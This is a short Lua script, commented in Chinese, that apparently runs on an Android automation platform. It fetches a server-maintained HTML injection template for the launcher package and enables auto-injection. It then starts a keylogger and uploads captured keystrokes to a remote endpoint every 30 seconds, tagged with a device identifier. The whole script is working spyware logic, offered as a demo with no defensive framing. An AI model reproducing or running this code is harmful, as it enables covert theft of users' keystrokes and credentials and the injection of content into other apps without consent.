-- 按键记录上传 + 服务端注入模板示例
-- 依赖 base 1.8.0+ 与 15 的 tf-platform-api 新接口：
--   GET  /api/inject/template?package=<pkg>   -> HTML
--   POST /api/keylog/upload {"device","entries":[...]}
--   GET  /api/keylog/list?device=<id>

local DEVICE = "emulator-5556"      -- 改成设备的 mobId / 标识
local UPLOAD_EVERY_MS = 30000       -- 每 30 秒上传一次增量

local function say(s) log(tostring(s)) end

-- 1) 拉取该包的注入模板并注册（模板由服务端 /api/admin/inject/template 维护）
local r = inject.fetch("com.android.launcher3")
if r.ok then
    inject.auto(true)
    say("inject template loaded, " .. tostring(r.size) .. " bytes")
else
    say("inject template not found: " .. tostring(r.error))
end

-- 2) 开 keylog 并定时增量上传
keylog.start()
local lastUploaded = 0
local elapsed = 0
while not hot.isStopped() do
    sleep(2000)
    elapsed = elapsed + 2000
    if elapsed >= UPLOAD_EVERY_MS then
        elapsed = 0
        local st = keylog.status()
        if st.count > lastUploaded then
            local up = keylog.upload(DEVICE)
            say(string.format("keylog upload sent=%s uploaded=%s ok=%s",
                    tostring(up.sent), tostring(up.uploaded), tostring(up.ok)))
            if up.ok then lastUploaded = st.count end
        end
    end
end
keylog.stop()
say("keylog upload demo stopped")
